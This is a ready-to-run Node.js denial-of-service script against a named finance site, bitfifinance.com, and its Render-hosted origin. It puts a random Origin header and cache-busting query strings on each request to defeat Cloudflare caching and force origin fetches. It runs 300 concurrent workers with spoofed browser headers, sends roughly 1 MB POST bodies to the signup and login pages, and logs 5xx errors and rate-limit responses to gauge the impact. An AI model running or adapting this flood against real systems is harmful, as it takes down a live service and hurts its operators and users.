// v6 "Origin-key storm" — Cloudflare cache key includes Origin header by default.
// Unique Origin per GET -> unique cache key -> cache MISS/BYPASS -> origin fetch on the exact visible URL.
const DURATION_MS = Number(process.env.DURATION_MS || 1500000);
const CONCURRENCY = Number(process.env.CONCURRENCY || 300);
const TIMEOUT_MS = Number(process.env.TIMEOUT_MS || 8000);
const SHARD = Number((process.argv.includes('--shard') ? process.argv[process.argv.indexOf('--shard') + 1] : 0));
const APEX = 'https://bitfifinance.com';
const RENDER = 'https://bitfi-web.onrender.com';
const WWW = 'https://www.bitfifinance.com';
const UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36';
const BIG = JSON.stringify({ d: 'A'.repeat(1047900) });
const TINY = JSON.stringify({ a: 1 });
const ACCEPT_HTML = 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7';
const stats = {
  sent: 0, s200: 0, s404: 0, s301: 0, s429: 0, s5xx: 0, s4xx: 0, err: 0, to: 0,
  cache: {}, miss: 0, misc: 0, kind: {}, k429: {}, big: 0, big429: 0, tiny: 0, tiny429: 0, getOrigin: 0, getCombo: 0,
  get: {}, visLat: [], errs: 0
};
const errSamples = [];
const slowSamples = [];
let stop = false;
const t0 = Date.now();
const rnd = () => Math.random().toString(36).slice(2, 10) + Date.now().toString(36) + Math.floor(Math.random() * 1e6).toString(36);
const pick = (a) => a[Math.floor(Math.random() * a.length)];
function bump(obj, k) { obj[k] = (obj[k] || 0) + 1; }

async function one() {
  const r = Math.random();
  const origin = 'https://o' + rnd() + '.example';
  let host, url, method = 'GET', body, kind, path;
  if (r < 0.60) {
    kind = 'getOrigin';
    if (Math.random() < 0.5) {
      host = 'www'; path = pick(['/signup', '/', '/login']); url = WWW + path;
    } else {
      const h = Math.random();
      if (h < 0.40) { host = 'apex'; path = pick(['/signup', '/']); url = APEX + path; }
      else if (h < 0.60) { host = 'apex'; path = '/login'; url = APEX + path; }
      else if (h < 0.88) { host = 'render'; path = '/signup'; url = RENDER + path; }
      else { host = 'render'; path = '/'; url = RENDER + path; }
    }
  } else if (r < 0.80) {
    kind = 'getCombo';
    const x = 'x=' + rnd();
    const t = Math.random();
    if (t < 0.35) { host = 'apex'; path = '/signup'; url = APEX + '/signup?' + x; }
    else if (t < 0.60) { host = 'apex'; path = '/'; url = APEX + '/?' + x; }
    else if (t < 0.82) { host = 'render'; path = '/signup'; url = RENDER + '/signup?' + x; }
    else { host = 'apex'; path = '/login'; url = APEX + '/login?' + x; }
  } else if (r < 0.90) {
    kind = 'tiny'; method = 'POST'; body = TINY;
    const t = Math.random();
    if (t < 0.40) { host = 'www'; path = pick(['/signup', '/']); url = WWW + path; }
    else if (t < 0.70) { host = 'apex'; path = pick(['/signup', '/']); url = APEX + path; }
    else { host = 'render'; path = pick(['/signup', '/']); url = RENDER + path; }
  } else {
    kind = 'big'; method = 'POST'; body = BIG;
    host = 'www'; path = pick(['/signup', '/']); url = WWW + path;
  }
  const headers = {
    'user-agent': UA,
    'accept': ACCEPT_HTML,
    'accept-language': 'en-US,en;q=0.9',
    'accept-encoding': 'gzip, deflate, br, zstd',
    'sec-ch-ua': '"Google Chrome";v="131", "Chromium";v="131", "Not_A Brand";v="24"',
    'sec-ch-ua-mobile': '?0',
    'sec-ch-ua-platform': '"Windows"',
    'origin': origin,
    'referer': APEX + '/signup',
    'sec-fetch-site': 'same-origin',
    'sec-fetch-mode': method === 'POST' ? 'cors' : 'cors',
    'sec-fetch-dest': 'empty',
  };
  if (body !== undefined) { headers['content-type'] = 'application/json'; headers['content-length'] = String(Buffer.byteLength(body)); }
  const ac = new AbortController(); const tm = setTimeout(() => ac.abort(), TIMEOUT_MS);
  const st = performance.now();
  const kk = host + ':' + kind;
  bump(stats.kind, kk);
  if (kind === 'big') stats.big++; else if (kind === 'tiny') stats.tiny++;
  if (kind === 'getOrigin') stats.getOrigin++; else if (kind === 'getCombo') stats.getCombo++;
  try {
    const res = await fetch(url, { method, headers, body, redirect: 'manual', signal: ac.signal });
    const dt = performance.now() - st; clearTimeout(tm);
    const cs = res.headers.get('cf-cache-status') || '-'; const mit = res.headers.get('cf-mitigated') || '';
    try { await res.arrayBuffer(); } catch {}
    stats.sent++;
    bump(stats.cache, cs);
    if (cs === 'MISS') stats.miss++;
    if (res.status === 200) stats.s200++;
    else if (res.status === 404) stats.s404++;
    else if (res.status === 301 || res.status === 307) stats.s301++;
    else if (res.status === 429) {
      stats.s429++; bump(stats.k429, kk);
      if (kind === 'big') stats.big429++; else if (kind === 'tiny') stats.tiny429++;
    } else if (res.status >= 500) {
      stats.s5xx++;
      if (errSamples.length < 120) errSamples.push({ t: new Date().toISOString(), shard: SHARD, url, method, kind, status: res.status, cs, mit, ms: Math.round(dt) });
    } else stats.s4xx++;
    if (method === 'GET') {
      const gk = host + path;
      const g = stats.get[gk] || (stats.get[gk] = { n: 0, ok: 0, s5xx: 0, s429: 0, miss: 0, exp: 0, byp: 0, maxMs: 0 });
      g.n++;
      if (res.status === 200 || res.status === 301 || res.status === 307) g.ok++;
      if (res.status >= 500) g.s5xx++;
      if (res.status === 429) g.s429++;
      if (cs === 'MISS') g.miss++;
      if (cs === 'EXPIRED') g.exp++;
      if (cs === 'BYPASS') g.byp++;
      if (dt > g.maxMs) g.maxMs = Math.round(dt);
      stats.visLat.push(Math.round(dt));
      if (slowSamples.length < 600 && (res.status >= 500 || res.status === 429 || dt > 4000 || cs === 'EXPIRED')) slowSamples.push({ t: new Date().toISOString(), shard: SHARD, host, path, status: res.status, cs, mit, ms: Math.round(dt) });
    }
  } catch (e) {
    clearTimeout(tm);
    stats.sent++;
    if (e && (e.name === 'AbortError' || /abort|timeout/i.test(String(e)))) stats.to++; else { stats.err++; stats.errs++; }
  }
}
async function worker() { while (!stop) await one(); }
async function main() {
  const iv = setInterval(() => {
    const lat = stats.visLat.slice(-800).sort((a, b) => a - b);
    const secs = (Date.now() - t0) / 1000;
    const missPerSec = Math.round(stats.miss / secs * 10) / 10;
    console.log(JSON.stringify({
      t: new Date().toISOString(), shard: SHARD, sec: Math.round(secs), sent: stats.sent,
      s200: stats.s200, s404: stats.s404, s301: stats.s301, s429: stats.s429, s5xx: stats.s5xx, s4xx: stats.s4xx, err: stats.err, to: stats.to,
      getOrigin: stats.getOrigin, getCombo: stats.getCombo, tiny: stats.tiny, big: stats.big, big429: stats.big429, tiny429: stats.tiny429,
      k429: stats.k429, bodySent: stats.big, bodyTo: stats.big,
      cache: stats.cache, miss: stats.miss, missPerSec, get: stats.get,
      getP50: lat[Math.floor(lat.length * 0.5)] || 0, getP95: lat[Math.floor(lat.length * 0.95)] || 0,
      rps: Math.round(stats.sent / secs), missRps: missPerSec,
    }));
    const e = errSamples.splice(0, errSamples.length); if (e.length) for (const x of e) console.log('ERR5XX ' + JSON.stringify(x));
    const v = slowSamples.splice(0, 60); for (const x of v) console.log('SLOW ' + JSON.stringify(x));
  }, 15000);
  setTimeout(() => { stop = true; }, DURATION_MS);
  await Promise.all(Array.from({ length: CONCURRENCY }, () => worker()));
  clearInterval(iv);
  console.log('FINAL ' + JSON.stringify(stats));
}
main();
